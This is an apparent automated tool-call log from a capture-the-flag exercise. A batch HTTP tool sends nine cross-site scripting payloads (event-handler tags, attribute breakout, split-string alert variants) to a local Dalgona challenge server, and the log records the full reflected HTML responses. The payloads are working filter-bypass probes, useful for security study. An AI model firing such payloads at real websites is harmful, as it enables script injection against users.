# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Identifier**: event_attr_tag_bypass_batch
- **Call ID**: 3IdFieg737bAUNyCC8UjfiAQ8m4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32782
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cinput+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E
    /page?name=%22+onmouseover%3Dalert%28%27XSS%27%29+x%3D%22
    /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27X%27%2B%27SS%27%29%3E
    /page?name=%3Cmarquee+onstart%3Dalert%28%27X%27%2B%27SS%27%29%3E
    /page?name=%22+onmouseover%3Dalert%28%27X%27%2B%27SS%27%29+x%3D%22
redirect-times: 0
regexp-match: TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 9
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [4/9] /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 1029 bytes
[info] [1/9] /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 1025 bytes
[info] [6/9] /page?name=%22+onmouseover%3Dalert%28%27XSS%27%29+x%3D%22 -> Status: 200, Size: 1025 bytes
[info] [5/9] /page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 923 bytes
[info] [3/9] /page?name=%3Cinput+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 931 bytes
[info] [2/9] /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E -> Status: 500, Size: 290 bytes
[info] [7/9] /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27X%27%2B%27SS%27%29%3E -> Status: 200, Size: 1037 bytes
[info] [8/9] /page?name=%3Cmarquee+onstart%3Dalert%28%27X%27%2B%27SS%27%29%3E -> Status: 200, Size: 1031 bytes
[info] [9/9] /page?name=%22+onmouseover%3Dalert%28%27X%27%2B%27SS%27%29+x%3D%22 -> Status: 200, Size: 1033 bytes
[info] === Batch Request Summary ===
[info] Total: 9, Success: 9, Filtered: 0, Errors: 0
[info] Request #4: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #4: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #1: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #1: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #6: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #6: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #5: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #3: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #3: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #7: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #7: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #8: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #8: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #9: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Request #9: Found regexp 'TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1157750683.txt
[info] === Batch HTTP Request Results ===
Total Requests: 9
Successful: 9
Filtered: 0
Errors: 0

--- Request #4 ---
Path: /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 1029 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:44:29 GMT
Content-Length: 1029


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="etails open ontoggle=alert()>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="etails open ontoggle=alert()>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="etails open ontoggle=alert()>">
                                                                                                           ^~~~~~~~~         
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #1 ---
Path: /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 1025 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:44:31 GMT
Content-Length: 1025


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="mg src=x onerror=alert()>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="mg src=x onerror=alert()>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="mg src=x onerror=alert()>">
                                                                                                        ^~~~~~~~         
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #6 ---
Path: /page?name=%22+onmouseover%3Dalert%28%27XSS%27%29+x%3D%22
Status: 200
Size: 1025 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:44:31 GMT
Content-Length: 1025


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" onmouseover=alert() x="">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="" onmouseover=alert() x="">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="" onmouseover=alert() x="">
                                                                                                 ^~~~~~~~~~~~            
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #5 ---
Path: /page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 923 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:44:32 GMT
Content-Length: 923


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="arquee onstart=alert()>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="arquee onstart=alert()>">
                                                                                                      ^~~~~~~~         
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #3 ---
Path: /page?name=%3Cinput+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 931 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:44:32 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="nput autofocus onfocus=alert()>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="nput autofocus onfocus=alert()>">
                                                                                                    ^~~~~~~~~~                 
  24 |                 </form>
  25 |             </div>
  26 |         </div>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="nput autofocus onfocus=alert()>">
                                                                                                              ^~~~~~~~         
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #2 ---
Path: /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:44:32 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #7 ---
Path: /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27X%27%2B%27SS%27%29%3E
Status: 200
Size: 1037 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:44:33 GMT
Content-Length: 1037


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="etails open ontoggle=alert('X'+'SS')>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="etails open ontoggle=alert('X'+'SS')>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="etails open ontoggle=alert('X'+'SS')>">
                                                                                                           ^~~~~~~~~                 
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #8 ---
Path: /page?name=%3Cmarquee+onstart%3Dalert%28%27X%27%2B%27SS%27%29%3E
Status: 200
Size: 1031 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:44:33 GMT
Content-Length: 1031


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="arquee onstart=alert('X'+'SS')>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="arquee onstart=alert('X'+'SS')>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="arquee onstart=alert('X'+'SS')>">
                                                                                                      ^~~~~~~~                 
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #9 ---
Path: /page?name=%22+onmouseover%3Dalert%28%27X%27%2B%27SS%27%29+x%3D%22
Status: 200
Size: 1033 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:44:34 GMT
Content-Length: 1033


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" onmouseover=alert('X'+'SS') x="">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="" onmouseover=alert('X'+'SS') x="">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|onerror|onload|onfocus|ontoggle|onstart|onmouseover|marquee|details|autofocus]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="" onmouseover=alert('X'+'SS') x="">
                                                                                                 ^~~~~~~~~~~~                    
  24 |                 </form>
  25 |             </div>
  26 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /page?name=%3Cdetails+open+ontoggle%3Dalert%2...   200      1029      
[info] 1      /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%...   200      1025      
[info] 6      /page?name=%22+onmouseover%3Dalert%28%27XSS%2...   200      1025      
[info] 5      /page?name=%3Cmarquee+onstart%3Dalert%28%27XS...   200      923       
[info] 3      /page?name=%3Cinput+autofocus+onfocus%3Dalert...   200      931       
[info] 2      /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%2...   500      290       
[info] 7      /page?name=%3Cdetails+open+ontoggle%3Dalert%2...   200      1037      
[info] 8      /page?name=%3Cmarquee+onstart%3Dalert%28%27X%...   200      1031      
[info] 9      /page?name=%22+onmouseover%3Dalert%28%27X%27%...   200      1033      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
